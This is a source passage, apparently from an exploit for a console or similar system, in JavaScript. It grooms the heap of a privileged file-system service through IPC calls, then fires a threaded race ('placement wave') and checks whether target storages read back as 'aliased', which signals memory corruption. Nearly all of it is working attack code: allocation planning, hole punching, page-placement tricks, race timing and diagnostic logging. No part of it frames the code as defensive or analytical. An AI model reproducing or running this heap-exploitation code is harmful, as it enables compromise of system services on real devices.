    const hold = prepared.commit ? waitForWaveGate(prepared.signal + BigInt(DONE_COMMIT)) : 0;

    note("7 stage: trigger done=" + waited +
        " guards=" + (Number(read8(prepared.signal + BigInt(DONE_GUARD_BASE))) & 0xff) + "/" +
        (Number(read8(prepared.signal + BigInt(DONE_GUARD_BASE + 8))) & 0xff) +
        " trigger=" + (Number(read8(prepared.signal + BigInt(DONE_TRIGGER))) & 0xff));

    /*
     * A trigger that never finished left its packets holding the request, not a reply, so
     * they are not parsed: cmifReply would read the descriptor block as a result word.
     */
    const replies = guards.map(guard => describeWaveReply(guard.packet));
    const joined = active.map(worker => {
        const rc = waitRawThread(worker.handle, 2000000000n, prepared.waitBuf);

        if (rc === 0) {
            closeRawThread(worker.handle);
        }

        return rc === 0 ? 1 : 0;
    });
    const after = sampleFree(readerSession, packet);

    const accounting = waited > 0
        ? prepared.accounting.map(buffer => parseCounterReply(buffer))
        : prepared.accounting.map(() => failure("trigger", "no accounting reply"));
    const reported = accounting.map(reply => reply.ok ? base.free - reply.free : null);
    const readbackAfter = readbackBefore
        ? readbackHandles.map(handle => measureReadback(handle, prepared.readbackBufs)) : null;
    const verdicts = readbackAfter
        ? readbackAfter.map((after, index) =>
            classifyReadback(readbackBefore[index], after)) : [];
    const hit = verdicts.findIndex(item => item === "aliased");
    const verdict = verdicts.length === 0 ? "skipped" : hit >= 0 ? "aliased" : "original";
    const triggerState = triggerTelemetry(prepared);

    note("7 wave release: close=" + signedHex(closeBytes) +
        " kick=" + signedHex(kickBytes) + " chunks=" + block.length +
        " closes=" + closeFailures + "/" + block.length +
        " kick-open=" + kickLabel + "/1");

    const packets = prepared.accounting.map(buffer => {
        const reply = cmifReply(buffer);
        const at = Number(reply.data);

        return "result=" + hex(Number(reply.result) >>> 0) + " start=" + hex(at) +
            " c0=" + hex(Number(read64(buffer + BigInt(at))) >>> 0) +
            " c5=" + hex(Number(read64(buffer + BigInt(at + 40))) >>> 0);
    });

    note("7 packets: " + packets.join(" | "));

    /*
     * Every sample is taken after the shot, so the largest one is the live set the copy landed
     * in: four guard chunks alone mean the trigger carved its slab, a page and five chunks mean
     * the shot took the fifth chunk of a fresh one.
     */
    const strongest = reported.filter(charge => charge !== null)
        .reduce((best, charge) => (best === null || charge > best ? charge : best), null);
    const pathByte = Number(read8(prepared.triggerSource)) & 0xff;

    /*
     * A zero completion byte at the snapshot is a rename that had not returned yet, so its two
     * chunks were still allocated when the trigger's copy took its own.
     */
    const parked = prepared.guards.filter((guard, index) =>
        (Number(read8(prepared.parkedBuf + BigInt(index))) & 0xff) === 0).length;

    note("7 parked: " + parked + "/" + prepared.guards.length +
        " bytes=" + prepared.guards.map((guard, index) =>
        Number(read8(prepared.parkedBuf + BigInt(index))) & 0xff).join(","));
    note("7 shot: post=" + (strongest === null ? "?" : signedHex(strongest)) +
        " aim=" + hex(TRIGGER_AIM) + " path=" + hex(TRIGGER_PATH_BYTES));
    note("7 gate: fire=" + fireLaunched + "/" + WAVE_GUARDS + "@" + fireAttempts +
        " charges=" + reported.map(charge =>
        charge === null ? "?" : signedHex(charge)).join(",") +
        " path=" + (pathByte === 0 ? "blanked" : hex(pathByte)) +
        " band=" + GATE_BANDS.map(band =>
        signedHex(band[0]) + ".." + signedHex(band[1])).join("|"));
    note("7 wave: charge=" + reported.map(charge =>
        charge === null ? "?" : signedHex(charge)).join(",") +
        " dose=" + (reported.some(charge => charge !== null &&
            GATE_BANDS.some(band => charge >= band[0] && charge <= band[1])) ?
        "in-band" : "off-band") +
        " replies=" + replies.join(",") +
        " waiting=" + waited + " joined=" + joined.join("/"));

    if (prepared.commit) {
        note("7 commit: launched=" + commitLaunched +
            " started=" + (Number(read8(prepared.signal + BigInt(START_COMMIT))) & 0xff) +
            " done=" + (Number(read8(prepared.signal + BigInt(DONE_COMMIT))) & 0xff) +
            " tailSlices=" + hold + " tailUs=" + (hold * 200) +
            " reply=" + describeWaveReply(prepared.commitPacket) +
            " head=" + packetHead(prepared.commitPacket) +
            " send=0x" + (Number(readFrameResult(prepared.commit.frame, COMMIT_SEND_STEP)) >>> 0).toString(16) +
            " hold=" + frameHold(prepared.commit, COMMIT_TICK_BEFORE, COMMIT_TICK_AFTER) +
            " armMs=" + prepared.armCommitMs);
    }

    if (prepared.pad && padHandle) {
        note("7 pad: reply=" + describeWaveReply(prepared.padPacket) +
            " started=" + (Number(read8(prepared.signal + BigInt(START_PAD))) & 0xff) +
            " done=" + (Number(read8(prepared.signal + BigInt(DONE_PAD))) & 0xff));
    }

    if (prepared.charge) {
        note("7 charge: send=0x" +
            (Number(readFrameResult(prepared.charge.frame, CHARGE_SEND_STEP)) >>> 0).toString(16) +
            " hold=" + frameHold(prepared.charge, CHARGE_TICK_BEFORE, CHARGE_TICK_AFTER));
    }

    if (prepared.load) {
        note("7 load: send=0x" +
            (Number(readFrameResult(prepared.load.frame, LOAD_SEND_STEP)) >>> 0).toString(16) +
            " hold=" + frameHold(prepared.load, LOAD_TICK_BEFORE, LOAD_TICK_AFTER));
    }

    note("7 trigger: " + triggerState +
        " reply=" + describeWaveReply(prepared.triggerPacket) +
        " readback=" + verdict +
        " hit=" + hit +
        " changed=" + verdicts.filter(item => item === "changed").length +
        "/" + verdicts.length +
        " control=" + (readbackAfter ? readbackAfter[0].control : "?") +
        " alias=" + (readbackAfter ? readbackAfter[0].alias : "?"));

    /*
     * Diagnostic only: the same commit, from the payload thread, right after the wave. Its
     * duration says whether the dirty data was still hot when the wave's commit ran, and its
     * result says whether the file system accepts the commit at this point. It changes nothing
     * in the window: the shot has already been fired.
     */
    const afterStarted = Date.now();
    const afterCommit = prepared?.commitHandle ? ipcCommit(prepared.commitHandle) : -1;
    const afterMs = Date.now() - afterStarted;

    note("7 after: commit=0x" + (Number(afterCommit) >>> 0).toString(16) +
        " ms=" + afterMs);

    return {kick, last: after.ok ? after : base};
}

/*
 * How many of one population a single session can hold before the service refuses. The cap is
 * per session, not global: the reservation groups open a fresh session for every 59 cmd-1200
 * objects, which is how the reference holds thousands of them. Anything we want to hold in
 * bulk therefore costs a session, not just an object.
 */
function planGroom(entryFree) {
    const pagesFree = Math.floor(entryFree / EXPECTED_PAGE_BYTES);
    const slack = entryFree - pagesFree * EXPECTED_PAGE_BYTES;
    const spanPages = Math.ceil(ORDER.targets * TARGET_BYTES_ESTIMATE / EXPECTED_PAGE_BYTES);

    return {
        entryFree,
        pagesFree,
        slack,
        alignObjects: Math.ceil(slack / 0x20),
        spanPages,
        keepPages: 1 + spanPages + GROOM_TAIL_PAGES
    };
}

async function runGroomingPipeline(readerSession, packet) {
    const step = (label, sample, remark) =>
        log(describeStep(label, last, sample, remark));
    let last = sampleFree(readerSession, packet);
    const sampleEntry = last.ok ? last.free : 0;

    if (!last.ok) {
        note("PIPELINE: entry read failed (" + last.detail + ")");
        return;
    }

    const arena = createArena(packet);

    if (!arena) {
        note("PIPELINE: could not open the arena session");
        return;
    }

    note("0 recount free=" + hex(last.free) + " arena root=" + hex(arena.root));

    /*
     * The plan, computed from the entry reading. It is logged before anything allocates, so a
     * run that goes wrong still shows which volumes the heap asked for.
     */
    const plan = planGroom(last.free);

    note("0 plan pages=" + plan.pagesFree + " slack=" + hex(plan.slack) +
        " align=" + plan.alignObjects + " span=" + plan.spanPages +
        " keep=" + plan.keepPages +
        " target=" + hex(TARGET_BYTES_ESTIMATE));

    /*
     * Armed here, before the shaping: the two session clones cost 0x1c0 each in the FS heap,
     * and paying for them between step 6 and the release would land inside the window the
     * wave is about to measure.
     */
    const armed = preparePlacementWave(readerSession);
    let wave = null;

    if (armed.ok) {
        wave = armed;
        note("wave armed: guards=" + armed.guards.length +
            " signal=" + hex(armed.signal) +
            " mountObjId=" + armed.mountObjId +
            " armCommit=0x" + (armed.armCommit >>> 0).toString(16) +
            "/" + armed.armCommitMs + "ms scheduling=" +
            armed.guards[0].worker.scheduling.priority + "," +
            armed.guards[1].worker.scheduling.priority + "," +
            armed.trigger.scheduling.priority + "/core" + armed.scheduling.core +
            " blocks=" + armed.dirtyWrites);
    } else {
        note("PIPELINE: solver wave unavailable (" + armed.stage +
            ": " + armed.detail + ")");
    }

    /*
     * The 5e pricing loop is gone. It opened and closed eight objects of the target class, and
     * those eight are exactly the free chunks the ten targets kept reusing -- measured as
     * 0x1b20 ten times over, never a page among them. Pricing is measured in place now, on the
     * allocations themselves, so nothing has to be opened just to be thrown away.
     */

    /* 1. Conditioning: eight light objects, eight heavy ones, then one exchange. */
    /*
     * The lights are cmd 2 on the same root, measured at 0x1C48 against the reference's
     * 0x1DA0. They share the heavy objects' class, which is the point: this step consumes the
     * remainder of a partial class-51 span, and a class-2 burst cannot do that.
     */
    const light = [];

    for (let index = 0; index < ORDER.light; index++) {
        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

        if (!opened.ok) {
            note("PIPELINE: light " + index + " failed (result=" + hex(opened.result) + ")");
            break;
        }

        light.push(opened.object);
    }

    const heavy = [];

    for (let index = 0; index < ORDER.heavy; index++) {
        const storage = openContentStorage(readerSession);

        if (storage) {
            heavy.push(storage);
        }
    }

    if (light.length !== ORDER.light || heavy.length !== ORDER.heavy) {
        note("PIPELINE: conditioning failed (light=" + light.length +
            " heavy=" + heavy.length + ")");
        light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
        heavy.forEach(handle => closeHandle(handle));
        return;
    }

    const conditioned = sampleFree(readerSession, packet);

    await step("1 conditioning", conditioned, "light=" + light.length +
        " heavy=" + heavy.length);
    last = conditioned;

    /* One exchange: a heavy slot becomes a light one, the fork's phase lever. */
    closeHandle(heavy.pop());

    const exchanged = sampleFree(readerSession, packet);

    await step("1b exchange", exchanged);
    last = exchanged;

    /* 2. Population: eight 0xD0 groups and eleven class-2 parking pages. */
    const groups = [];

    for (let index = 0; index < ORDER.groups; index++) {
        const group = openReservationGroup(readerSession, packet, ORDER.groupObjects);

        if (!group.ok) {
            note("PIPELINE: group " + index + " failed (" + group.error + ")");
            groups.forEach(item => closeReservationGroup(item, true, packet));
            light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
            heavy.forEach(handle => closeHandle(handle));
            return;
        }

        groups.push(group);
    }

    const population = sampleFree(readerSession, packet);

    await step("2 groups", population, "groups=" + groups.length +
        " objects=" + groups.length * ORDER.groupObjects);
    last = population;

    const parking = [];

    for (let index = 0; index < ORDER.parkingPages; index++) {
        const page = openBurst(arena, packet, PAGE_OBJECTS);

        if (!page.ok) {
            note("PIPELINE: parking page " + index + " failed (" + page.detail + ")");
            parking.forEach(item => releaseBurst(item, packet));
            groups.forEach(item => closeReservationGroup(item, true, packet));
            light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
            heavy.forEach(handle => closeHandle(handle));
            return;
        }

        parking.push(page);
    }

    const parked = sampleFree(readerSession, packet);

    await step("2b parking", parked, "pages=" + parking.length);
    last = parked;

    /* 3. The hole: one uninterrupted burst, released at once, then a 33-object edge. */
    const hole = openBurst(arena, packet, ORDER.holePages * PAGE_OBJECTS + ORDER.holeTail);

    if (!hole.ok) {
        note("PIPELINE: hole burst failed (" + hole.detail + ")");
        return;
    }

    const holeHeld = sampleFree(readerSession, packet);

    await step("3 hole held", holeHeld, "objects=" + hole.objects.length);
    last = holeHeld;

    releaseBurst(hole, packet);

    const holeReleased = sampleFree(readerSession, packet);

    await step("3b hole released", holeReleased);
    last = holeReleased;

    const edge = openBurst(arena, packet, ORDER.holeTail);

    if (!edge.ok) {
        note("PIPELINE: hole edge failed (" + edge.detail + ")");
        return;
    }

    const edged = sampleFree(readerSession, packet);

    await step("3c hole edge", edged, "objects=" + edge.objects.length);
    last = edged;

    /*
     * 4. The hold. Everything above the pages we mean to keep is consumed and kept alive, so
     * that when the synchronizer asks for P there is exactly one free extent left and P is
     * carved at its base. Everything the span will need sits directly above P, and no medium
     * block exists anywhere else for the allocator to prefer: it is the only block there is.
     *
     * cmd 2 is the lever for this, not the class-2 burst. It costs 0x1B48 (1.7 pages) per
     * object and a session holds 499 of them, which is 851 pages -- the whole heap. The
     * class-2 burst caps at 14307 objects, 112 pages, so it can never do this job.
     */
    const beforeHold = sampleFree(readerSession, packet);
    /*
     * Only the span's own pages are kept. The commit does not need page cache here: its 1 MiB
     * of blocks is allocated when the file is created, in the ordinary phase, and the 56
     * in-wave writes only touch blocks that already exist -- they measured 0x7C0, not 256
     * pages. Keeping less is what lets the hold reach the cmd 2 cap, which is the saturation
     * the reference gets from its 35 heavy storages.
     */
    const keepPages = 1 + plan.spanPages + GROOM_TAIL_PAGES;
    const keepBytes = keepPages * EXPECTED_PAGE_BYTES;
    const holdBytes = beforeHold.ok ? Math.max(0, beforeHold.free - keepBytes) : 0;
    const bulkObjects = Math.min(Math.floor(holdBytes / BULK_OBJECT_BYTES), BULK_OBJECT_LIMIT);
    const remainBytes = holdBytes - bulkObjects * BULK_OBJECT_BYTES;
    const fineObjects = Math.max(0, Math.min(Math.floor(remainBytes / 0x20), PAGE_OBJECTS));

    note("4 plan: free=" + (beforeHold.ok ? hex(beforeHold.free) : "?") +
        " keep=" + keepPages + " pages hold=" + hex(holdBytes) +
        " bulk=" + bulkObjects + " fine=" + fineObjects);

    const hold = [];

    for (let index = 0; index < bulkObjects; index++) {
        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

        if (!opened.ok) {
            note("PIPELINE: hold " + index + " failed result=" + hex(opened.result));
            break;
        }

        hold.push({session: arena.session, object: opened.object});
    }

    const fine = fineObjects > 0 ? openBurst(arena, packet, fineObjects) : null;
    let held = sampleFree(readerSession, packet);

    /*
     * A floor, because the hold is the one step that can starve everything after it: below it
     * the reservation burst dies part way and the run is wasted. Better a line in the log than
     * a console that has to be power cycled.
     */
    if (held.ok && held.free < GROOM_FLOOR_BYTES) {
        note("FATAL: hold left " + hex(held.free) + " below the floor " +
            hex(GROOM_FLOOR_BYTES) + "; the groom would starve the wave.");

        return;
    }

    await step("4 hold", held, "bulk=" + hold.length + "/" + bulkObjects +
        " fine=" + (fine?.ok ? fine.objects.length : 0) + "/" + fineObjects +
        " keep=" + hex(keepBytes));
    last = held;

    /*
     * The conditioning storages stay open. Closing them is what hands the target class its
     * free chunks back: eight of them plus the four from the calibration are exactly the dozen
     * the ten targets happily reuse, measured as 0x1b20 every time. Kept alive, their chunks
     * are occupied, so the targets have to carve pages from the frontier -- which is the whole
     * condition for the span to sit where the aim expects it.
     */
    /*
     * 5. Page P. The synchronizer opens 255 objects, keeps the one at index 127 and retires
     * its neighbours, so the permanent object sits in the first fresh page whatever the
     * prior-hole phase was.
     */
    /*
     * P plus the span's pages, in one burst. The permanent keeps index 255 inside the first
     * page; everything else is retired, which leaves P full once the children arrive and the
     * span's pages free directly above it.
     */
    const synchronizerObjects = PAGE_OBJECTS * (1 + plan.spanPages);

    note("5 reservation burst: objects=" + synchronizerObjects +
        " pages=" + (1 + plan.spanPages) + " permanent=" + ORDER.synchronizerPermanent);

    const synchronizer = openBurst(arena, packet, synchronizerObjects);

    if (!synchronizer.ok) {
        note("PIPELINE: synchronizer failed (" + synchronizer.detail + ")");
        return;
    }

    const synchronizerHeld = sampleFree(readerSession, packet);

    await step("5 synchronizer held", synchronizerHeld,
               "objects=" + synchronizer.objects.length);
    last = synchronizerHeld;

    let retired = 0;

    for (let index = 0; index < synchronizer.objects.length; index++) {
        if (index === ORDER.synchronizerPermanent) {
            continue;
        }

        if (closeDomainObjectNow(synchronizer.session,
                                 synchronizer.objects[index], packet) === 0) {
            retired++;
        }
    }

    const pageP = sampleFree(readerSession, packet);

    await step("5b page P", pageP, "retired=" + retired + "/" +
        (synchronizerObjects - 1) +
        " permanent=" + hex(synchronizer.objects[ORDER.synchronizerPermanent]));
    last = pageP;

    /*
     * 5c. Fill the page. The permanent sits in the first fresh page with 127 free slots
     * around it; these children are what make the page full, so no later class-2 allocation
     * can split it. A fill that costs more than 127 chunks means the children carved another
     * page, which is the synchronizer missing its target.
     */
    /* One allocation first: it says whether the 127 free slots of the permanent's page are
     * still reachable, before the fill of 127 hides the answer inside a page charge. */
    const single = openBurst(arena, packet, 1);
    const singleRead = sampleFree(readerSession, packet);

    await step("5c0 single", singleRead, "cost=" +
        (pageP.ok && singleRead.ok ? hex(pageP.free - singleRead.free) : "?"));

    const children = openPageChildren(arena.session, arena.root, packet,
                                      ORDER.synchronizerFill);

    if (!children.ok) {
        note("PIPELINE: page fill failed (" + children.detail + ")");
        return;
    }

    const filled = sampleFree(readerSession, packet);
    const fillBytes = filled.ok && singleRead.ok ? singleRead.free - filled.free : null;
    const fillExpected = ORDER.synchronizerFill * 0x20;

    await step("5c page filled", filled, "children=" + children.objects.length +
        " expected=" + hex(fillExpected) +
        (fillBytes === null ? "" : fillBytes === fillExpected ? " exact" : " MISMATCH"));
    last = filled;

    /*
     * 6. The fork's releaseTargetParking: seven class-2 chunks go back right before the span
     * opens, no earlier. It is not about freeing memory, it is about the shape of the class-2
     * arena at the moment the span asks for room.
     */
    const gaveBack = [];

    for (let index = 0; index < TARGET_PARKING_RELEASE; index++) {
        const page = parking[parking.length - 1];

        if (!page || page.objects.length === 0) {
            break;
        }

        const object = page.objects.pop();

        if (closeDomainObjectNow(page.session, object, packet) === 0) {
            gaveBack.push(object);
        }
    }

    const unparked = sampleFree(readerSession, packet);

    await step("6a parking release", unparked, "chunks=" + gaveBack.length + "/" +
        TARGET_PARKING_RELEASE);
    last = unparked;

    /*
     * 6. Targets: the content storages that form the span above P. Nothing else is released
     * between the parking and this point: the span has to be carved from the frontier, and any
     * free span handed back first is a span it could take instead.
     */
    const targets = [];

    /*
     * The pair that once produced a page carve in the guards' dose: fill the old slab with six
     * file opens, then one more path request that has to carve. Measured then as 0x1d20 (page
     * plus four chunks plus a transient) and 0x16c0 (page plus one rename). Both runs fired and
     * both read `original`, but their header carried no alias at all, so that verdict said
     * nothing about the geometry. Now it does.
     */
    const slabFill = [];
    const slabHandles = [];

    for (const path of wave ? wave.waveFillPaths : []) {
        const handle = ipcOpenFile(wave.commitHandle, path, 2);

        if (handle) {
            slabFill.push(path);
            slabHandles.push(handle);
        }
    }

    const slabSource = allocPage(PATH_BYTES + 0x100);
    const slabSpawned = slabSource ? spawnPathSlab(packet, slabSource) : "no-buffer";
    const slabSample = sampleFree(readerSession, packet);

    /*
     * The wave opens the same six files again for the real fill, and a write open on a file
     * this session already holds is refused. The page carve the spawn just measured is all
     * step 6 is for, so the handles go back once the sample is taken.
     */
    slabHandles.forEach(handle => closeHandle(handle));

    note("6 slab: fill=" + slabFill.length + "/" + (wave ? wave.waveFillPaths.length : 0) +
        " spawn=" + slabSpawned +
        " free=" + hex(slabSample.ok ? slabSample.free : 0));

    for (let index = 0; index < ORDER.targets; index++) {
        const beforeTarget = sampleFree(readerSession, packet);
        const opened = openDomainCommand(arena.session, arena.root, HEAVY_CMD, packet);

        if (!opened.ok) {
            note("PIPELINE: target " + index + " failed result=" + hex(opened.result) +
                " transport=" + hex(opened.transport));
            break;
        }

        const afterTarget = sampleFree(readerSession, packet);
        const delta = beforeTarget.ok && afterTarget.ok
            ? beforeTarget.free - afterTarget.free : null;

        note("6 target " + index + ": delta=" + (delta === null ? "?" : signedHex(delta)) +
            " " + classifyTargetCost(delta, TARGET_BYTES_ESTIMATE));

        targets.push(opened.object);
    }

    const targeted = sampleFree(readerSession, packet);

    await step("6 targets", targeted, "storages=" + targets.length);
    last = targeted;

    /*
     * 6b. The fork's pin. One page of class-2 anchors has to cost exactly one page: cheaper
     * means the slab still had a page's worth of free slots, dearer means the burst carved
     * more than one page. Either way the reservation is not the single full page the aim
     * assumes, and this reading says so without needing a hit to prove it.
     */
    const pin = openBurst(arena, packet, PAGE_OBJECTS);
    const pinned = sampleFree(readerSession, packet);
    const pinBytes = targeted.ok && pinned.ok ? targeted.free - pinned.free : null;

    await step("6b pin", pinned, "anchors=" + (pin.ok ? pin.objects.length : 0) +
        " expected=" + hex(EXPECTED_PAGE_BYTES) +
        (pinBytes === null ? "" : pinBytes === EXPECTED_PAGE_BYTES ? " exact" : " MISMATCH"));

    last = pinned;

    /*
     * 5d and 7. The page's own proof and the wave. Closing the 128 chunks returns nothing by
     * itself, because the slab keeps its pages; the block comes back on the next allocation.
     * The wave does the release in band, lets the kick return the page, then starts the guard
     * renames on the hole that leaves. The log line carries both readings.
     */
    const pageBlock = children.objects.slice();

    pageBlock.push(synchronizer.objects[ORDER.synchronizerPermanent]);

    /*
     * The targets join the readback set: they are the storages the forged way can land on, and
     * the arming candidate is only one of them.
     */
    if (wave) {
        wave.readbackHandles = [wave.candidate, ...targets];
    }

    const fired = await runPlacementWave({readerSession, packet, arena, block: pageBlock,
        prepared: wave});

    last = fired.last;

    note("PIPELINE summary: entry=" + hex(last.free) +
        " targets=" + targets.length + " permanent=" +
        hex(synchronizer.objects[ORDER.synchronizerPermanent]));

    /*
     * Every handle this pipeline opened is released here, newest first, so a second run
     * starts from the state the first one found.
     */
    hold.forEach(item => closeDomainObjectNow(item.session, item.object, packet));
    targets.forEach(handle => closeHandle(handle));
    releaseBurst(fired.kick, packet);
    releaseBurst(pin, packet);
    releaseBurst(fine, packet);
    releaseBurst(single, packet);
    releaseBurst(edge, packet);
    releaseBurst(synchronizer, packet);
    parking.forEach(item => releaseBurst(item, packet));
    groups.forEach(item => closeReservationGroup(item, true, packet));
    light.forEach(object => closeDomainObjectNow(arena.session, object, packet));

    if (wave) {
        wave.guards.forEach(guard => closeHandle(guard.handle));

        if (wave.padHandle) {
            closeHandle(wave.padHandle);
            wave.padHandle = 0;
        }

        closeHandle(wave.triggerHandle);
        closeHandle(wave.candidate);

        if (wave.chargeFile) {
            closeHandle(wave.chargeFile);
            wave.chargeFile = 0;
        }

        if (wave.commitHandle) {
            ipcDeleteDirectoryRecursively(wave.commitHandle, WAVE_DIR);
            ipcCommit(wave.commitHandle);
            closeHandle(wave.commitHandle);
        }
    }

    closeHandle(arena.session);
    await waitMs(SETTLE_MS);

    /*
     * Compared to a floor, not to the exact entry value: a few pages stay missing after every
     * run, the counter jitters by 0x50, and demanding equality made the log cry wolf while the
     * heap was in the state a next run can start from.
     */
    const recovered = await reconcileHeap(readerSession, packet,
                                          Math.max(ENTRY_FREE_MIN, sampleEntry - RECOVERY_SLACK));

    note("PIPELINE cleanup: free=" + hex(recovered.free) +
        " entry=" + hex(sampleEntry) +
        " recovered=" + (recovered.ok ? "yes/" + recovered.attempts : "no/" + recovered.attempts) +
        " curve=" + curveText(recovered) +
        " drift=" + (recovered.ok ? hex(recovered.free - sampleEntry) : "?"));
}
